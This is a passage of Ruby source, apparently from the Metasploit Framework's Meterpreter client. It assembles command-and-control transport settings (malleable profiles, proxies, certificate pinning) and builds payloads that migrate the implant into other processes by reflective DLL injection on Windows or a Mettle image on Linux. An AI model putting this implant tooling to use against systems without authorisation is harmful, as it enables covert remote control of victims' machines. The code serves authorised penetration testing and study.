    # UA + GET/POST sub-groups) and layer the rest on top; otherwise build a
    # bare C2 group.
    if (opts[:c2_profile] || '').empty?
      c2_tlv = GroupTlv.new(TLV_TYPE_C2)
      has_profile = false
    else
      profile = Msf::Payload::MalleableC2::Parser.new.parse(opts[:c2_profile])
      c2_tlv = profile.to_tlv
      has_profile = true
    end

    if opts[:comm_timeout]
      c2_tlv.add_tlv(TLV_TYPE_C2_COMM_TIMEOUT, opts[:comm_timeout])
    end

    if opts[:retry_total]
      c2_tlv.add_tlv(TLV_TYPE_C2_RETRY_TOTAL, opts[:retry_total])
    end

    if opts[:retry_wait]
      c2_tlv.add_tlv(TLV_TYPE_C2_RETRY_WAIT, opts[:retry_wait])
    end

    # do more magic work for http(s) payloads
    unless transport.ends_with?('tcp')
      if opts[:uri]
        url << '/' unless opts[:uri].start_with?('/')
        url << opts[:uri]
        url << '/' unless opts[:uri].end_with?('/')
      else
        sum = uri_checksum_lookup(:connect)
        url << generate_uri_uuid(sum, opts[:uuid]) + '/'
      end

      # When a profile is supplied it controls the UA; otherwise add a default.
      unless has_profile
        opts[:ua] ||= Rex::UserAgent.random
        c2_tlv.add_tlv(TLV_TYPE_C2_UA, opts[:ua])
      end

      if transport == 'reverse_https' && opts[:cert] # currently only https transport offers ssl
        hash = Rex::Socket::X509Certificate.get_cert_file_hash(opts[:cert])
        c2_tlv.add_tlv(TLV_TYPE_C2_CERT_HASH, hash)
      end

      if opts[:proxy_host] && opts[:proxy_port]
        prefix = 'http://'
        prefix = 'socks=' if opts[:proxy_type].to_s.downcase == 'socks'
        proxy = "#{prefix}#{Rex::Socket.to_authority(opts[:proxy_host], opts[:proxy_port])}"
        c2_tlv.add_tlv(TLV_TYPE_C2_PROXY_URL, proxy)

        if opts[:proxy_user]
          c2_tlv.add_tlv(TLV_TYPE_C2_PROXY_USER, opts[:proxy_user])
        end
        if opts[:proxy_pass]
          c2_tlv.add_tlv(TLV_TYPE_C2_PROXY_PASS, opts[:proxy_pass])
        end
      end

    end

    c2_tlv.add_tlv(TLV_TYPE_C2_URL, url)

    request.tlvs << c2_tlv

    request
  end

  #
  # Create a full Windows-specific migration payload specific to the target process.
  #
  def generate_migrate_windows_payload(target_process)
    c = Class.new(::Msf::Payload)
    c.include(::Msf::Payload::Stager)

    # Include the appropriate reflective dll injection module for the target process architecture...
    # Used to generate a reflective DLL when migrating. This is yet another
    # argument for moving the meterpreter client into the Msf namespace.
    if target_process['arch'] == ARCH_X86
      c.include(::Msf::Payload::Windows::MeterpreterLoader)
    elsif target_process['arch'] == ARCH_X64
      c.include(::Msf::Payload::Windows::MeterpreterLoader_x64)
    else
      raise RuntimeError, "Unsupported target architecture '#{target_process['arch']}' for process '#{target_process['name']}'.", caller
    end

    # Create the migrate stager
    migrate_stager = c.new

    migrate_stager.stage_meterpreter({ datastore: { 'MeterpreterDebugBuild' => client.debug_build } })
  end

  def generate_migrate_linux_payload(target_process, transport:, payload_uuid:, session_guid:)
    c = Class.new(::Msf::Payload)
    c.include(::Msf::Payload::Stager)
    target_arch = normalize_migrate_arch(target_process['arch'])
    unless Migration::ARCHITECTURES.key?(target_arch)
      raise RuntimeError, "Unsupported target architecture '#{target_process['arch']}' for process '#{target_process['name']}'.", caller
    end

    c.include(::Msf::Payload::Linux::MeterpreterLoader)

    image_options = {
      uuid: payload_uuid,
      session_guid: session_guid,
      debug: client.debug_build ? 3 : nil
    }
    if migrate_transport(transport[:url]) == :reconnect
      image_options[:transport_config] = [migration_http_transport(transport)]
    else
      image_options[:inherited_transport] = true
    end

    c.new('Name' => 'Linux Mettle Migration Image', 'Platform' => 'linux', 'Arch' => target_arch).stage_meterpreter(image_options)
  end

  def migration_http_transport(transport)
    connection_id = (transport[:c2_uuid].presence || client.conn_id).to_s.delete_prefix('/').delete_suffix('/')
    unless connection_id.match?(/\A[A-Za-z0-9_-]+\z/)
      raise RuntimeError, 'Unable to determine the active HTTP connection identifier', caller
    end

    # Retain the complete C2 group, including nested GET/POST profiles and
    # fields that this client does not otherwise expose in transport_list.
    config = GroupTlv.new(TLV_TYPE_C2)
    config.from_r(transport.fetch(:c2_tlv).to_r)
    uri = URI(transport[:url])
    uri.path = "/#{connection_id}/"
    uri.query = nil
    uri.fragment = nil
    config.add_tlv(TLV_TYPE_C2_URL, uri.to_s, true)
    config.add_tlv(TLV_TYPE_C2_UUID, connection_id, true)
    config
  end

  #
  # Create a full migration payload specific to the target process.
  #
  def generate_migrate_payload(target_process, transport:, payload_uuid:, session_guid:)
    case client.platform
    when 'windows'
      generate_migrate_windows_payload(target_process)
    when 'linux'
      generate_migrate_linux_payload(
        target_process,
        transport: transport,
        payload_uuid: payload_uuid,
        session_guid: session_guid
      )
    else
      raise RuntimeError, "Unsupported platform '#{client.platform}'"
    end
  end
end

end; end; end
